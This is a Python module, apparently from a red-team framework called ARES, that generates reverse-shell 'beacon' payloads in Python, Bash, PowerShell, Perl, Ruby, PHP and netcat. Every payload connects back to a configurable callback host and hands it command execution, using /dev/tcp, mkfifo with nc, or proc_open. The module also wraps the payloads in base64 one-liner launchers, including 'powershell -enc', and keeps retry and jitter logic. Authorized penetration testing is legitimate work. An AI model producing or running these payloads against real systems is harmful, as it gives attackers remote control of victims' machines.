"""ARES C2 Beacon Generator - Creates reverse shell payloads for authorized exercises.
Generates beacons in multiple languages for different target environments.
For authorized penetration testing exercises only.
"""

from __future__ import annotations
import base64
import os
import textwrap
import time
from dataclasses import dataclass
from pathlib import Path


@dataclass
class BeaconConfig:
    callback_host: str
    callback_port: int = 4443
    beacon_type: str = "python"  # python, bash, powershell, perl, ruby, php, netcat
    use_tls: bool = False
    sleep_interval: int = 5
    jitter: float = 0.2
    user_agent: str = "Mozilla/5.0"
    max_retries: int = 10


def generate_beacon(config: BeaconConfig) -> str:
    """Generate a reverse shell beacon payload."""
    generators = {
        "python": _gen_python_beacon,
        "bash": _gen_bash_beacon,
        "powershell": _gen_powershell_beacon,
        "perl": _gen_perl_beacon,
        "ruby": _gen_ruby_beacon,
        "php": _gen_php_beacon,
        "netcat": _gen_netcat_beacon,
    }

    gen = generators.get(config.beacon_type)
    if not gen:
        raise ValueError(f"Unknown beacon type: {config.beacon_type}. "
                        f"Available: {', '.join(generators.keys())}")
    return gen(config)


def _gen_python_beacon(cfg: BeaconConfig) -> str:
    """Generate Python reverse shell beacon with reconnect logic."""
    tls_import = "import ssl" if cfg.use_tls else ""
    tls_wrap = f"""
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        s = ctx.wrap_socket(s, server_hostname='{cfg.callback_host}')""" if cfg.use_tls else ""

    return textwrap.dedent(f"""\
    #!/usr/bin/env python3
    # ARES Beacon - For authorized testing only
    import socket, subprocess, os, sys, time, random
    {tls_import}

    CALLBACK = '{cfg.callback_host}'
    PORT = {cfg.callback_port}
    SLEEP = {cfg.sleep_interval}
    JITTER = {cfg.jitter}
    MAX_RETRY = {cfg.max_retries}

    def beacon():
        retries = 0
        while retries < MAX_RETRY:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(30){tls_wrap}
                s.connect((CALLBACK, PORT))
                # Send system info
                info = f"{{socket.gethostname()}}|{{os.getlogin()}}|{{sys.platform}}|{{os.getpid()}}\\n"
                s.send(info.encode())
                while True:
                    cmd = s.recv(4096).decode('utf-8', errors='replace').strip()
                    if not cmd:
                        break
                    if cmd.lower() == 'exit':
                        break
                    if cmd.startswith('cd '):
                        try:
                            os.chdir(cmd[3:].strip())
                            s.send(f"Changed to {{os.getcwd()}}\\n".encode())
                        except Exception as e:
                            s.send(f"Error: {{e}}\\n".encode())
                        continue
                    try:
                        proc = subprocess.run(
                            cmd, shell=True, capture_output=True,
                            text=True, timeout=120, cwd=os.getcwd()
                        )
                        output = proc.stdout + proc.stderr
                        if not output:
                            output = "(no output)\\n"
                        s.send(output.encode('utf-8', errors='replace'))
                    except subprocess.TimeoutExpired:
                        s.send(b"[TIMEOUT] Command exceeded 120s\\n")
                    except Exception as e:
                        s.send(f"[ERROR] {{e}}\\n".encode())
                s.close()
            except Exception:
                pass
            retries += 1
            jitter_sleep = SLEEP + random.uniform(-SLEEP * JITTER, SLEEP * JITTER)
            time.sleep(max(1, jitter_sleep))

    if __name__ == '__main__':
        beacon()
    """)


def _gen_bash_beacon(cfg: BeaconConfig) -> str:
    """Generate Bash reverse shell."""
    if cfg.use_tls:
        return textwrap.dedent(f"""\
        #!/bin/bash
        # ARES Beacon - For authorized testing only
        mkfifo /tmp/.ares_pipe 2>/dev/null
        while true; do
            openssl s_client -quiet -connect {cfg.callback_host}:{cfg.callback_port} < /tmp/.ares_pipe | /bin/bash 2>&1 | tee /tmp/.ares_pipe
            sleep {cfg.sleep_interval}
        done
        rm -f /tmp/.ares_pipe
        """)

    return textwrap.dedent(f"""\
    #!/bin/bash
    # ARES Beacon - For authorized testing only
    RETRIES=0
    while [ $RETRIES -lt {cfg.max_retries} ]; do
        /bin/bash -i >& /dev/tcp/{cfg.callback_host}/{cfg.callback_port} 0>&1 2>/dev/null
        RETRIES=$((RETRIES + 1))
        sleep {cfg.sleep_interval}
    done
    """)


def _gen_powershell_beacon(cfg: BeaconConfig) -> str:
    """Generate PowerShell reverse shell beacon."""
    tls_block = """
        $sslStream = New-Object System.Net.Security.SslStream($stream, $false, ({$true}))
        $sslStream.AuthenticateAsClient($CallbackHost)
        $stream = $sslStream""" if cfg.use_tls else ""

    return textwrap.dedent(f"""\
    # ARES Beacon - For authorized testing only
    $CallbackHost = '{cfg.callback_host}'
    $CallbackPort = {cfg.callback_port}
    $MaxRetries = {cfg.max_retries}
    $Sleep = {cfg.sleep_interval}

    $retries = 0
    while ($retries -lt $MaxRetries) {{
        try {{
            $client = New-Object System.Net.Sockets.TCPClient($CallbackHost, $CallbackPort)
            $stream = $client.GetStream(){tls_block}
            $writer = New-Object System.IO.StreamWriter($stream)
            $reader = New-Object System.IO.StreamReader($stream)
            $writer.AutoFlush = $true

            # Send system info
            $info = "$env:COMPUTERNAME|$env:USERNAME|Windows|$PID"
            $writer.WriteLine($info)

            while ($client.Connected) {{
                $cmd = $reader.ReadLine()
                if (-not $cmd -or $cmd -eq 'exit') {{ break }}

                try {{
                    $output = Invoke-Expression $cmd 2>&1 | Out-String
                    if (-not $output) {{ $output = "(no output)" }}
                    $writer.Write($output)
                }} catch {{
                    $writer.WriteLine("[ERROR] $($_.Exception.Message)")
                }}
            }}
            $client.Close()
        }} catch {{}}

        $retries++
        Start-Sleep -Seconds $Sleep
    }}
    """)


def _gen_perl_beacon(cfg: BeaconConfig) -> str:
    return textwrap.dedent(f"""\
    #!/usr/bin/perl
    # ARES Beacon - For authorized testing only
    use Socket;
    for (1..{cfg.max_retries}) {{
        socket(S, PF_INET, SOCK_STREAM, getprotobyname('tcp'));
        if (connect(S, sockaddr_in({cfg.callback_port}, inet_aton('{cfg.callback_host}')))) {{
            open(STDIN, '>&S'); open(STDOUT, '>&S'); open(STDERR, '>&S');
            exec('/bin/bash -i');
        }}
        sleep({cfg.sleep_interval});
    }}
    """)


def _gen_ruby_beacon(cfg: BeaconConfig) -> str:
    return textwrap.dedent(f"""\
    #!/usr/bin/env ruby
    # ARES Beacon - For authorized testing only
    require 'socket'
    {cfg.max_retries}.times do
      begin
        s = TCPSocket.new('{cfg.callback_host}', {cfg.callback_port})
        while (cmd = s.gets)
          output = `#{{cmd.strip}} 2>&1`
          s.print(output)
        end
        s.close
      rescue => e
        sleep({cfg.sleep_interval})
      end
    end
    """)


def _gen_php_beacon(cfg: BeaconConfig) -> str:
    return textwrap.dedent(f"""\
    <?php
    // ARES Beacon - For authorized testing only
    set_time_limit(0);
    for ($i = 0; $i < {cfg.max_retries}; $i++) {{
        $sock = @fsockopen('{cfg.callback_host}', {cfg.callback_port});
        if ($sock) {{
            $desc = array(0 => $sock, 1 => $sock, 2 => $sock);
            $proc = proc_open('/bin/bash', $desc, $pipes);
            if (is_resource($proc)) {{
                while (!feof($sock)) {{
                    // keep alive
                    usleep(100000);
                }}
                proc_close($proc);
            }}
            fclose($sock);
        }}
        sleep({cfg.sleep_interval});
    }}
    ?>
    """)


def _gen_netcat_beacon(cfg: BeaconConfig) -> str:
    return textwrap.dedent(f"""\
    #!/bin/bash
    # ARES Beacon (netcat) - For authorized testing only
    for i in $(seq 1 {cfg.max_retries}); do
        rm -f /tmp/.ares_f
        mkfifo /tmp/.ares_f 2>/dev/null
        cat /tmp/.ares_f | /bin/bash -i 2>&1 | nc {cfg.callback_host} {cfg.callback_port} > /tmp/.ares_f 2>/dev/null
        rm -f /tmp/.ares_f
        sleep {cfg.sleep_interval}
    done
    """)


def generate_encoded_beacon(config: BeaconConfig) -> dict:
    """Generate beacon with multiple encoding options."""
    raw = generate_beacon(config)

    result = {
        "type": config.beacon_type,
        "raw": raw,
        "base64": base64.b64encode(raw.encode()).decode(),
    }

    # Generate one-liner launchers
    if config.beacon_type == "python":
        b64 = result["base64"]
        result["oneliner"] = f"python3 -c \"import base64;exec(base64.b64decode('{b64}'))\""

    elif config.beacon_type == "bash":
        b64 = result["base64"]
        result["oneliner"] = f"echo {b64} | base64 -d | bash"

    elif config.beacon_type == "powershell":
        # PowerShell uses UTF-16LE base64
        ps_b64 = base64.b64encode(raw.encode("utf-16-le")).decode()
        result["oneliner"] = f"powershell -enc {ps_b64}"

    return result


def save_beacon(config: BeaconConfig, output_dir: str = "data/beacons") -> str:
    """Generate and save beacon to file."""
    Path(output_dir).mkdir(parents=True, exist_ok=True)

    payload = generate_beacon(config)
    ext_map = {
        "python": ".py", "bash": ".sh", "powershell": ".ps1",
        "perl": ".pl", "ruby": ".rb", "php": ".php", "netcat": ".sh",
    }
    ext = ext_map.get(config.beacon_type, ".txt")
    filename = f"ares_beacon_{config.beacon_type}_{int(time.time())}{ext}"
    filepath = os.path.join(output_dir, filename)

    with open(filepath, "w") as f:
        f.write(payload)

    if config.beacon_type in ("python", "bash", "perl", "ruby", "netcat"):
        os.chmod(filepath, 0o755)

    return filepath


def list_beacon_types() -> list[dict]:
    """List available beacon types with descriptions."""
    return [
        {"type": "python", "platforms": "Linux/macOS/Windows", "features": "Full-featured, reconnect, cd support"},
        {"type": "bash", "platforms": "Linux/macOS", "features": "Native bash, TLS option"},
        {"type": "powershell", "platforms": "Windows", "features": "Full PowerShell, TLS option"},
        {"type": "perl", "platforms": "Linux/macOS", "features": "Lightweight, widely available"},
        {"type": "ruby", "platforms": "Linux/macOS", "features": "Command execution with output"},
        {"type": "php", "platforms": "Web servers", "features": "Web shell beacon"},
        {"type": "netcat", "platforms": "Linux/macOS", "features": "Minimal, uses mkfifo+nc"},
    ]
